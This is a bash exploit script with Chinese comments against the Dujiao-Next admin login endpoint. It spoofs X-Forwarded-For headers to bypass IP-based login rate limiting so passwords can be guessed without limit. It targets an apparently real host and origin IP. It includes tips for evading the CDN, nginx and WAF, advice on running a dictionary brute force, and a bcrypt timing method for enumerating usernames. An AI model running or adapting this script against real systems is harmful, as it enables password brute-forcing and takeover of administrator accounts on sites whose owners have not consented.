#!/usr/bin/env bash
# Dujiao-Next 管理端登录：X-Forwarded-For 伪造 → 绕过 IP 级登录限速
# 适用：Dujiao-Next（Go/Gin），/api/v1/admin/login，信封 {status_code,msg,data}
# 用途：证明限速键取 c.ClientIP() 且信任 XFF；随后可换随机 XFF 做无限次口令验证
set -u

HOST="${HOST:-dj.pgid.club}"          # 管理端域名（或 vhost）
ORIGIN_IP="${ORIGIN_IP:-}"            # 已知源站 IP，填了就 --connect-to 直连
HTTPS="${HTTPS:-https}"
BASE="${HTTPS}://${HOST}"
USER_NAME="${USER_NAME:-admin}"
PASS="${PASS:-zz1}"                   # 任意错误口令；真实口令在字典里替换

CURL=(curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' --noproxy '*')
if [ -n "$ORIGIN_IP" ]; then
  CURL+=(--connect-to "${HOST}:443:${ORIGIN_IP}:443")
fi

post() {  # $1 = 附加 header（可为空）, $2 = 口令
  local hdr="$1" pwd="$2"
  if [ -n "$hdr" ]; then
    "${CURL[@]}" -X POST "$BASE/api/v1/admin/login" \
      -H "Host: $HOST" -H 'Content-Type: text/plain' -H "$hdr" \
      --data-binary "{\"username\":\"$USER_NAME\",\"password\":\"$pwd\"}"
  else
    "${CURL[@]}" -X POST "$BASE/api/v1/admin/login" \
      -H "Host: $HOST" -H 'Content-Type: text/plain' \
      --data-binary "{\"username\":\"$USER_NAME\",\"password\":\"$pwd\"}"
  fi
}

echo "== [1] 基线：不加头，连发 6 次，观察第 5 次起是否 429 =="
for i in $(seq 1 6); do
  printf 'no-xff#%d: ' "$i"; post "" "$PASS"
done

echo
echo "== [2] 伪造 XFF 后重发（期望立刻恢复 200 + status_code=401）=="
for ip in 10.11.12.13 10.11.12.14 172.16.9.9; do
  printf 'xff=%s: ' "$ip"; post "X-Forwarded-For: $ip" "$PASS"
done

echo
echo "== [3] 阴性对照：X-Real-IP 不参与限速键（期望仍是 429）=="
printf 'x-real-ip: '; post "X-Real-IP: 10.11.12.15" "$PASS"

echo
echo "== [4] 无限次验证示例：每请求换随机 XFF，连续 30+ 次应无 429/403 =="
for i in $(seq 1 30); do
  printf 'rand-xff#%02d: ' "$i"
  post "X-Forwarded-For: 10.$((RANDOM%254)).$((RANDOM%254)).$((RANDOM%254))" "probe${i}!"
done

# ------------------------------------------------------------------
# 判读
#   [1] 第 5 次起 → HTTP 200/113B 但 body.status_code=429（msg 含「登录尝试过多」，900 秒后重试）
#   [2] 任意伪造 XFF → 立刻恢复 body.status_code=401「用户名或密码错误」 ⇒ 绕过成立
#   [3] X-Real-IP 仍 429 ⇒ 只有 X-Forwarded-For 进 ClientIP
#   [4] 30+ 次全 401、无一次 429/403 ⇒ 每个伪造 IP 独立配额 = 无限次口令验证
#
# 常见失败原因
#   - 走了系统代理 / CDN：XFF 被前置覆写或直接回到边缘，看不到应用层 429/401；必须 --noproxy '*' 并 --connect-to 直连源站。
#   - 前置 nginx 用 $remote_addr 另做了一层 CC 限速：应用层绕过成立但连接层仍被 403 封；降低速率（3–5 req/s）或轮换真实出口。
#   - 目标不是 Dujiao-Next：信封不是 {status_code,msg,data}，或路径是 /admin/login；先指纹再打。
#   - 已打满旧配额且前置也按真实 IP 封：先等 900s 或换出口，再用 XFF 通道。
#   - Gin 显式 SetTrustedProxies 收紧过（只信任内网/固定代理）→ 公网伪造 XFF 不再生效，改用直接轮换出口 IP。
#
# 用法
#   bash dujiao_next_xff_ratelimit_bypass.sh
#   ORIGIN_IP=72.18.214.156 HOST=dj.pgid.club bash dujiao_next_xff_ratelimit_bypass.sh
#   可配合 Content-Type: text/plain 绕 WAF「弱口令拦截」（见 kb code=dujiao-next-admin-login-waf-content-type-plaintext-bypass）
#   拿到 401 后直接接字典（python requests 复用连接，1–3 req/s，每请求随机 XFF）
#
# 源码依据
#   github.com/dujiao-next/dujiao-next v1.0.2
#     internal/router/rate_limit.go  管理端登录限速使用 KeyByIP
#     限速键 = c.ClientIP()，Gin 默认 TrustedProxies 覆盖全部来源 → 采信 X-Forwarded-For 首段
#
# 附：用户名存在性判定（同通道，随机 XFF 下采样，避免被 429 打断）
#   对 admin 与随机 10 位不存在用户各发 4 次，比较 %{time_total}：
#     admin ≈ 0.79s，不存在用户 ≈ 0.70s，恒差 ~90ms（一次 bcrypt cost10 比对）
#   判据：中位差 >= 50ms 且两组区间不重叠 ⇒ 该用户名存在
#   同机制详见 kb code=dujiao-next-v150-admin-login-bcrypt-timing-username-enum